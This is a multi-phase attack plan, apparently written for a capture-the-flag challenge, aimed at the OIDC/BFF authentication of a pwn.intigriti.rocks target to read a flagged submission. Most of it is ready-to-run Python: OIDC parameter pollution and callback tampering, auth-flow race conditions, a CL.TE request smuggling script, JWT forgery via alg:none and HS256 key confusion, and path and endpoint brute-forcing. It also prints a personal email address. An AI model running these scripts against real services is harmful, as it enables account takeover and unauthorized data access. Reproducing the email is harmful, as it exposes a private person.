# Pass 39 — Definitive Auth Breach

## Mandate

This is the attack that breaks through. 38 passes of enumeration proved every
researcher-role endpoint is locked. The auth layer is the ONLY remaining
target. This pass attacks it from every angle simultaneously.

## Architecture We Now Know

**Single OIDC client `bff-init`** (confidential, PAR-required) on Duende
IdentityServer at login.pwn.intigriti.rocks.

**Duende BFF at app.pwn** handles ALL auth flows:
- `/auth/researcher` → researcher cookie
- `/auth/company` → company cookie (IF account has company role, else researcher fallback)
- `/auth/support` → support cookie (IF account has support role, else researcher fallback)
- `/auth/dashboard` → redirects to `/researcher/dashboard`
- `/auth/developer` → Stencil.js app (dead)
- `/auth/bot` → SPA HTML (dead)

**BFF management endpoints** (require `X-CSRF: 1` header + session cookie):
- `/bff/user` — claims array
- `/bff/login` — login trigger
- `/bff/logout` — logout trigger
- `/bff/diagnostics` — session diagnostics
- `/bff/backchannel` — back-channel logout receiver

**Token flow**:
1. BFF initiates PAR to IdP with client_secret
2. IdP redirects user to authorize → login (SSO session reused)
3. IdP redirects back to `/signin-oidc` with auth code + state
4. BFF exchanges code for tokens using client_secret
5. BFF stores tokens server-side in session
6. BFF sets cookie based on user role claims

**Company external API** at `api.pwn.intigriti.rocks/external/company/v1`:
- `/submissions/FLAGPROJECT-MSH5B19R` → 401 (exists, needs company PAT)
- `/submissions`, `/programs`, `/payouts` → all 401

**SPA reveals**: Function `getSubmission(code)` returns
`/auth/company?redirect=/submissions/${code}` — the SPA knows about company
auth redirect for viewing submissions.

**Seven roles**: RESEARCHER, COMPANY, TRIAGE, SUPPORT, REWARD_SYSTEM, BOT, DEVELOPER

**IdP grant types**: authorization_code, client_credentials, refresh_token,
implicit, password, device_code, CIBA, token-exchange — ALL need client_secret.

**Silent auth**: `/auth/silent/${portal}` — iframe-based, OPTIONS check first.
Portal is "researcher" in SPA but endpoint accepts any string.

---

## PHASE 0 — VPN as Role Assigner (NEW THEORY)

The VPN provides network access to `*.pwn.intigriti.rocks`. We've treated it
as transparent infrastructure, but it might be part of the authorization model.

**Theory**: The VPN injects role headers, routes by IP pool, or uses
certificate-based attributes to tell the backend "this is a researcher." If
true, no amount of OIDC/BFF manipulation changes our role — the decision
already happened at the network layer.

**Investigation targets**:
1. VPN config file — multiple profiles, cert attributes, server entries
2. VPN-assigned IP — which pool? What range?
3. Headers the VPN injects — role headers, group headers, cert forwarding
4. DNS resolution — different records for different roles?
5. Direct backend access — CloudFront d*.cloudfront.net URL, ALB hostname
6. Role header injection — if backend trusts VPN-injected headers, can we
   inject our own?

**Why this matters**: If the VPN is the role assigner, then:
- The `/auth/company` fallback to researcher happens because the VPN tells the
  BFF "this connection is researcher"
- The BFF doesn't check the user's account role — it reads a VPN-injected header
- Bypassing the VPN or forging the header is the REAL attack path
- All our OIDC attacks were doomed from the start because the role decision
  happens before the OIDC flow even begins

---

## PHASE 1 — Re-authenticate & Intelligence Gathering

### Step 1A: Get fresh cookies
```
User must log in at app.pwn.intigriti.rocks and export cookies.
OR: Use the browser to navigate to /auth/dashboard, complete login,
then extract cookies from browser storage.
```
Email: ogunlanadayo01187@gmail.com

### Step 1B: BFF Management Endpoints (FIRST priority after fresh cookies)

These have NEVER been called with proper headers. This is critical intelligence.

```python
import requests

BASE = "https://app.pwn.intigriti.rocks"
COOKIES = {
    "__Host-Intigriti.Web.Researcher": "<FRESH_COOKIE>",
    "__Host-Intigriti.CsrfToken.Researcher": "<FRESH_CSRF>"
}
HEADERS = {
    "X-CSRF": "1",
    "X-Intigriti-Username": "treyky"
}

# 1. /bff/user — reveals exact claim structure
r = requests.get(f"{BASE}/bff/user", headers=HEADERS, cookies=COOKIES)
print(f"/bff/user: {r.status_code}")
print(r.text[:2000])

# 2. /bff/diagnostics — might reveal session info, tokens
r = requests.get(f"{BASE}/bff/diagnostics", headers=HEADERS, cookies=COOKIES)
print(f"/bff/diagnostics: {r.status_code}")
print(r.text[:2000])

# 3. /bff/backchannel — back-channel logout handler
for method in ["GET", "POST"]:
    r = requests.request(method, f"{BASE}/bff/backchannel", headers=HEADERS, cookies=COOKIES)
    print(f"/bff/backchannel {method}: {r.status_code}")
    print(r.text[:500])

# 4. /bff/login with different acr_values and scope params
for params in [
    {"returnUrl": "/auth/company"},
    {"returnUrl": "/submissions/FLAGPROJECT-MSH5B19R"},
    {"acr_values": "company"},
    {"scope": "openid profile company:read"},
]:
    r = requests.get(f"{BASE}/bff/login", headers=HEADERS, cookies=COOKIES, params=params)
    print(f"/bff/login {params}: {r.status_code} → {r.headers.get('Location', 'no redirect')[:200]}")
```

### Step 1C: SPA Config
```bash
curl -s https://app.pwn.intigriti.rocks/researcher/assets/config/env.json
```

---

## PHASE 2 — Company Auth Flow Interception (PRIMARY ATTACK)

The SPA itself has a path to company auth: `/auth/company?redirect=/submissions/{code}`.
The BFF starts a REAL company OIDC flow. Our account falls back to researcher
because it lacks company role. BUT: there are multiple exploitation windows.

### Attack 2A: Full flow capture with Playwright
```python
# Use Playwright to navigate the full company auth flow
# Capture EVERY redirect, cookie set, and header

from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    context = browser.new_context()

    # Set existing researcher cookies first
    context.add_cookies([...])

    page = context.new_page()

    # Capture all responses
    responses = []
    page.on("response", lambda r: responses.append({
        "url": r.url,
        "status": r.status,
        "headers": dict(r.headers),
    }))

    # Navigate company auth flow
    page.goto("https://app.pwn.intigriti.rocks/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R")

    # Wait for redirects to complete
    page.wait_for_load_state("networkidle")

    # Print every step of the flow
    for r in responses:
        print(f"{r['status']} {r['url'][:150]}")
        if 'set-cookie' in r['headers']:
            print(f"  SET-COOKIE: {r['headers']['set-cookie'][:200]}")
        if 'location' in r['headers']:
            print(f"  LOCATION: {r['headers']['location'][:200]}")

    # Check ALL cookies after the flow
    cookies = context.cookies()
    for c in cookies:
        print(f"  COOKIE: {c['name']}={c['value'][:50]}...")

    # NOW immediately test: did we get company access?
    page2 = context.new_page()
    page2.set_extra_http_headers({"X-CSRF": "1", "X-Intigriti-Username": "treyky"})

    # Test /bff/user right after company auth
    resp = page2.goto("https://app.pwn.intigriti.rocks/bff/user")
    print(f"\n/bff/user after company flow: {resp.status}")
    print(resp.text()[:2000])

    # Test company submission access through BFF proxy
    resp = page2.goto("https://app.pwn.intigriti.rocks/api/core/submissions/FLAGPROJECT-MSH5B19R")
    print(f"\nFLAGPROJECT via BFF: {resp.status}")
    print(resp.text()[:2000])
```

### Attack 2B: Parameter pollution on /auth/company
```python
# The BFF reads the redirect param and constructs a PAR request.
# What if we inject OIDC parameters through the redirect or as extra query params?

COMPANY_URLS = [
    # Standard
    "/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R",

    # Scope injection via extra params
    "/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R&scope=openid+profile+company:read",
    "/auth/company?scope=openid+profile+company:submissions:read&redirect=/",

    # ACR values injection
    "/auth/company?acr_values=urn:intigriti:role:company&redirect=/",
    "/auth/company?acr_values=company&redirect=/",

    # Claims parameter injection (request specific claims in ID token)
    "/auth/company?claims={\"id_token\":{\"role\":{\"value\":\"company\"}}}&redirect=/",

    # Prompt manipulation
    "/auth/company?prompt=consent&redirect=/",
    "/auth/company?prompt=login+consent&redirect=/",

    # Response type manipulation
    "/auth/company?response_type=code+id_token&redirect=/",
    "/auth/company?response_type=token&redirect=/",

    # Login hint with company email
    "/auth/company?login_hint=admin@intigriti.com&redirect=/",
    "/auth/company?login_hint=company@intigriti.com&redirect=/",

    # Double redirect injection
    "/auth/company?redirect=/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R",
]
```

### Attack 2C: OIDC callback manipulation
```python
# After capturing the company auth flow, we have:
# - The state parameter from the PAR request
# - The auth code from the IdP
#
# Try replaying the callback with manipulated parameters

# 1. Capture the /signin-oidc callback URL from the company flow
# 2. Modify the callback:
#    - Remove state → might skip role check
#    - Add scope=company:read to callback
#    - Replay with different iss claim
#    - Send the code twice (race condition)

# Also: start TWO auth flows simultaneously - researcher and company
# The BFF might confuse the sessions/states
```

### Attack 2D: Race condition - simultaneous auth flows
```python
# Start company auth flow in one tab, researcher in another
# The BFF stores OIDC state in the session
# If both flows are in-flight, the BFF might mix up which tokens go where

import asyncio
import aiohttp

async def race_auth():
    async with aiohttp.ClientSession() as session:
        # Start both flows simultaneously
        tasks = [
            session.get(f"{BASE}/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R",
                       allow_redirects=False),
            session.get(f"{BASE}/auth/researcher?redirect=/submissions/FLAGPROJECT-MSH5B19R",
                       allow_redirects=False),
        ]
        results = await asyncio.gather(*tasks)
        for r in results:
            print(f"{r.url} → {r.status} Location: {r.headers.get('Location', 'none')[:200]}")
```

---

## PHASE 3 — Silent Auth Portal Swap

The SPA uses `/auth/silent/researcher` for token refresh.
What if we request `/auth/silent/company`?

```python
# Check if silent auth is supported for different portals
for portal in ["researcher", "company", "triage", "support", "dashboard", "admin", "bot", "developer"]:
    r = requests.options(f"{BASE}/auth/silent/{portal}",
                        headers={"X-Intigriti-Username": "treyky"},
                        cookies=COOKIES)
    print(f"/auth/silent/{portal} OPTIONS: {r.status_code}")
    if r.status_code == 200:
        print(f"  Response: {r.text[:500]}")

# If company silent auth is supported, try completing it
# The silent auth flow:
# 1. OPTIONS /auth/silent/{portal} → check if supported
# 2. Create iframe to /auth/silent/{portal}?attempt=1&user={userId}
# 3. Listen for postMessage with success=true
# 4. Token is set in the response

# If we can get a silent company auth to succeed, we get company tokens
# without the BFF's role-check fallback
```

---

## PHASE 4 — BFF Proxy Path Manipulation

The BFF proxies `/api/*` to backend services. Try role-prefixed paths.

```python
TARGET = "FLAGPROJECT-MSH5B19R"

PROXY_PATHS = [
    # Direct submission access (no role prefix)
    f"/api/core/submissions/{TARGET}",
    f"/api/core/submission/{TARGET}",

    # Company-prefixed paths
    f"/api/core/company/submissions/{TARGET}",
    f"/api/core/company/submission/{TARGET}",
    f"/api/company/submissions/{TARGET}",
    f"/api/company/core/submissions/{TARGET}",

    # Triage-prefixed paths
    f"/api/core/triage/submissions/{TARGET}",
    f"/api/triage/submissions/{TARGET}",

    # Admin paths
    f"/api/core/admin/submissions/{TARGET}",
    f"/api/admin/submissions/{TARGET}",

    # Internal paths
    f"/api/core/internal/submissions/{TARGET}",
    f"/api/internal/submissions/{TARGET}",

    # Agent-prefixed paths
    f"/api/agents/submissions/{TARGET}",
    f"/api/agents/submission/{TARGET}",

    # Version manipulation
    f"/api/core/v2/submissions/{TARGET}",
    f"/api/core/v1/submissions/{TARGET}",

    # External API through BFF proxy
    f"/api/external/company/v1/submissions/{TARGET}",
    f"/api/external/company/v2/submissions/{TARGET}",

    # File API for submission attachments
    f"/api/file/submissions/{TARGET}",

    # Try without the researcher ownership check
    f"/api/core/submissions/{TARGET}/details",
    f"/api/core/submissions/{TARGET}/full",
    f"/api/core/submissions/{TARGET}/pocDescription",
    f"/api/core/submissions/{TARGET}/poc",
]

for path in PROXY_PATHS:
    r = requests.get(f"{BASE}{path}", headers=HEADERS, cookies=COOKIES)
    if r.status_code != 404:
        print(f"[{r.status_code}] {path}")
        if r.status_code == 200:
            print(f"  BODY: {r.text[:500]}")
```

---

## PHASE 5 — Token Exchange & Grant Type Attacks

The IdP supports `urn:ietf:params:oauth:grant-type:token-exchange`.
The BFF might have a token exchange endpoint.

```python
# Try token exchange through BFF endpoints
TOKEN_EXCHANGE_PATHS = [
    "/bff/token",
    "/bff/token-exchange",
    "/api/token",
    "/api/auth/token",
    "/api/core/token",
    "/connect/token",  # proxied through BFF?
    "/.well-known/token",
]

for path in TOKEN_EXCHANGE_PATHS:
    for method in ["GET", "POST"]:
        r = requests.request(method, f"{BASE}{path}",
                           headers={**HEADERS, "X-CSRF": "1"},
                           cookies=COOKIES,
                           data={
                               "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
                               "subject_token_type": "urn:ietf:params:oauth:token-type:access_token",
                               "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
                               "scope": "company:read",
                           } if method == "POST" else None)
        if r.status_code not in [404, 405]:
            print(f"[{r.status_code}] {method} {path}")
            print(f"  {r.text[:500]}")
```

---

## PHASE 6 — HTTP Request Smuggling / Desync

CloudFront → BFF (YARP) → Backend. Chain of proxies = potential desync.

```python
# CL.TE smuggling attempt
# CloudFront uses Content-Length, backend might use Transfer-Encoding

import socket
import ssl

def smuggle_request(host, path, smuggled_path):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    context = ssl.create_default_context()
    sock = context.wrap_socket(sock, server_hostname=host)
    sock.connect((host, 443))

    # CL.TE: Content-Length covers both requests, TE sees chunked
    smuggled = f"GET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nX-Intigriti-Username: treyky\r\n\r\n"
    body = f"0\r\n\r\n{smuggled}"

    request = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Cookie: __Host-Intigriti.Web.Researcher=<COOKIE>\r\n"
        f"X-Intigriti-Username: treyky\r\n"
        f"\r\n"
        f"{body}"
    )

    sock.send(request.encode())
    response = sock.recv(4096)
    return response.decode()

# Try smuggling a company submission read
result = smuggle_request(
    "app.pwn.intigriti.rocks",
    "/api/core/submissions",  # legit path
    f"/api/core/submissions/FLAGPROJECT-MSH5B19R"  # smuggled
)
```

IMPORTANT: Be gentle with this — 1 attempt only. If 400/502, stop immediately.

---

## PHASE 7 — SignalR Server-Side Methods

The WSS hub at `/api/user/events` has 0 invokable methods client-side,
but the server might have more.

```python
import websockets
import json

async def probe_signalr():
    uri = "wss://app.pwn.intigriti.rocks/api/user/events?negotiated=true"
    async with websockets.connect(uri, extra_headers={
        "Cookie": f"__Host-Intigriti.Web.Researcher=<COOKIE>",
        "X-Intigriti-Username": "treyky"
    }) as ws:
        # Handshake
        await ws.send('{"protocol":"json","version":1}\x1e')
        resp = await ws.recv()
        print(f"Handshake: {resp}")

        # Try server methods
        methods = [
            "GetSubmission",
            "GetSubmissionDetails",
            "FetchSubmission",
            "ReadSubmission",
            "GetSubmissionPoc",
            "GetPocDescription",
            "Subscribe",
            "JoinRoom",
            "GetNotifications",
            "GetMessages",
            "SendMessage",
            "ListSubmissions",
            "SearchSubmissions",
            "GetUserSubmissions",
            "GetCompanySubmissions",
            "StreamSubmission",
        ]

        for i, method in enumerate(methods):
            msg = json.dumps({
                "type": 1,  # Invocation
                "invocationId": str(i),
                "target": method,
                "arguments": ["FLAGPROJECT-MSH5B19R"]
            }) + "\x1e"
            await ws.send(msg)

            try:
                resp = await asyncio.wait_for(ws.recv(), timeout=3)
                print(f"{method}: {resp}")
            except asyncio.TimeoutError:
                print(f"{method}: timeout (might be streaming)")
```

---

## PHASE 8 — Agent Token Forgery

The agents API uses "signed tenant-scoped session tokens".

```python
import jwt
import json
import time

# The JWKS has one RS256 key (kid A31A5...)
# Try algorithm confusion attacks on /api/agents/sessions

JWKS_URL = "https://login.pwn.intigriti.rocks/.well-known/openid-configuration/jwks"
# Fetch the RSA public key from JWKS

# 1. alg:none
token_none = jwt.encode(
    {"sub": "treyky", "role": "triage", "iat": int(time.time()), "exp": int(time.time()) + 3600},
    key="",
    algorithm="none"
)

# 2. HMAC with RSA public key (CVE-2016-5431 style)
# If backend accepts HS256, using the RSA public key as HMAC secret
rsa_pub_pem = "<RSA_PUBLIC_KEY_PEM>"
token_hmac = jwt.encode(
    {"sub": "treyky", "role": "triage", "iat": int(time.time()), "exp": int(time.time()) + 3600},
    key=rsa_pub_pem,
    algorithm="HS256"
)

# 3. Try these tokens at agents endpoints
for token in [token_none, token_hmac]:
    r = requests.get(f"{BASE}/api/agents/sessions",
                    headers={
                        "Authorization": f"Bearer {token}",
                        "X-Intigriti-Username": "treyky"
                    })
    print(f"agents/sessions: {r.status_code}")
    if r.status_code != 401:
        print(f"  BODY: {r.text[:500]}")
```

---

## PHASE 9 — OIDC Discovery Deep Dive

```python
# Endpoints on the IdP we haven't fully explored

IDP = "https://login.pwn.intigriti.rocks"
IDP_PATHS = [
    # Session management
    "/connect/checksession",

    # Try PAR with manipulated redirect_uri
    # (the BFF normally does this, but what if we replay a PAR with extra scopes?)

    # UserInfo endpoint (usually needs access token)
    "/connect/userinfo",

    # Token endpoint with token-exchange grant
    "/connect/token",

    # Introspection (needs client auth but try anyway)
    "/connect/introspect",

    # Device flow initiation
    "/connect/deviceauthorization",

    # Hidden endpoints
    "/api/v1/users",
    "/admin",
    "/admin/clients",
    "/admin/scopes",
    "/.well-known/oauth-authorization-server",
    "/connect/jwks",
    "/grants",
    "/consent",
    "/diagnostics",
    "/serversidesessions",
]
```

---

## PHASE 10 — Company Swagger & Undocumented Endpoints

```python
# The company swagger at /external/company/swagger returned 302
# Follow the redirect with proper headers

r = requests.get("https://api.pwn.intigriti.rocks/external/company/swagger",
                 headers={"X-Intigriti-Username": "treyky"},
                 allow_redirects=True)
print(f"Company swagger: {r.status_code}")
print(r.text[:5000])

# Also try swagger JSON directly
for path in [
    "/external/company/swagger/v1/swagger.json",
    "/external/company/swagger.json",
    "/external/company/v1/swagger.json",
    "/external/company/openapi.json",
    "/external/company/api-docs",
]:
    r = requests.get(f"https://api.pwn.intigriti.rocks{path}",
                    headers={"X-Intigriti-Username": "treyky"})
    if r.status_code != 404:
        print(f"[{r.status_code}] {path}")
        print(r.text[:2000])
```

---

## EXECUTION ORDER

1. **Re-authenticate** (get fresh cookies)
2. **Phase 1B**: BFF management endpoints with X-CSRF:1 (CRITICAL — never done before)
3. **Phase 1C**: Fetch env.json
4. **Phase 2A**: Full company auth flow capture with Playwright
5. **Phase 3**: Silent auth portal swap check
6. **Phase 4**: BFF proxy path manipulation
7. **Phase 5**: Token exchange endpoints
8. **Phase 2B**: Parameter pollution on /auth/company
9. **Phase 7**: SignalR server methods
10. **Phase 6**: Request smuggling (ONE careful attempt)
11. **Phase 8**: Agent token forgery
12. **Phase 9**: IdP deep dive
13. **Phase 10**: Company swagger

## WHAT WE'RE LOOKING FOR

The flag is in `pocDescription` field of submission `FLAGPROJECT-MSH5B19R`.
Any path that returns submission content — through any role, any API, any
proxy path, any token type — is a win.

**Most likely to succeed**:
1. BFF management endpoints reveal claim structure that exposes a weakness
2. Company auth flow has a race condition or parameter pollution vulnerability
3. Silent auth for company portal bypasses the BFF role check
4. BFF proxy accepts role-prefixed paths that bypass ownership checks
5. SignalR hub has undiscovered server methods that return submission data
